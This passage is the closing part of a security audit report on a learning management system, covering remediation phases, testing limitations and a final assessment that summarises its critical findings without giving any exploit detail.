   * Add a check against `users.is_active` to invalidate tokens for deactivated accounts.
3. **Remediate Teacher Horizontal Access Control (BOLA):**
   * Enforce ownership and allocation checks in `teacher.route.ts` using `teacher_assignments`.

### Phase 3: Data Security & Transport Controls (Days 6–10)
1. **Enable Strict Database TLS Verification:**
   * Download the official Supabase CA root certificate and configure `ssl: { rejectUnauthorized: true, ca: ... }`.
2. **Sanitize CSV Exports:**
   * Escape leading formula operators (`=`, `+`, `-`, `@`, `|`) in `admin.route.ts`.
3. **Sanitize URL Schemes for Links:**
   * Validate that all `fileUrl` values begin with `https://` or institutional storage prefixes.

### Phase 4: Architectural Enhancements & Feature Completion (Days 11–20)
1. **Migrate Session Storage to HttpOnly Cookies:**
   * Remove token storage from `localStorage`; implement `HttpOnly`, `Secure`, `SameSite=Strict` cookies.
2. **Implement Password Reset Flow:**
   * Build self-service password recovery utilizing `password_reset_tokens`.
3. **Design and Implement Parent Portal:**
   * Develop parent-scoped routes and UI views allowing parents to view linked student academic reports.

---

## 17. Security Testing Limitations

1. **Static Analysis & Code Review Only:** The assessment was conducted purely via static code analysis, architectural threat modeling, and dependency inspection. Active dynamic penetration testing, fuzzing, or credential brute-forcing against live endpoints was intentionally not performed.
2. **External Cloud & IAM Infrastructure:** Direct access to the Supabase Cloud Management Console, AWS VPC settings, DNS configurations, and WAF/DDoS policies was not provided. Configuration of cloud-level IAM, VPC peering, and database backups could not be verified.
3. **Simulated Integrations:** RFID and QR attendance tap readers are implemented via software simulation endpoints; physical hardware firmware and hardware cryptographic security could not be tested.

---

## 18. Final Security Assessment

The LPF IntelliLearn Learning Management System provides a solid foundation of business logic and comprehensive schema designs covering complex academic requirements. However, **the application currently exhibits critical security vulnerabilities that preclude production deployment in its current state.**

The most pressing issues include hardcoded database credentials in git, universal authentication bypasses in edge middleware, an unauthenticated student API, and permissive CORS reflection. 

Remediation of the Critical and High findings outlined in this report will establish the necessary security baseline for institutional deployment.

**Audit Status:** COMPLETE  
**Remediation Status:** AWAITING USER APPROVAL (NO CODE CHANGES APPLIED)

---
*Report generated and validated by Senior Application Security Engineer.*
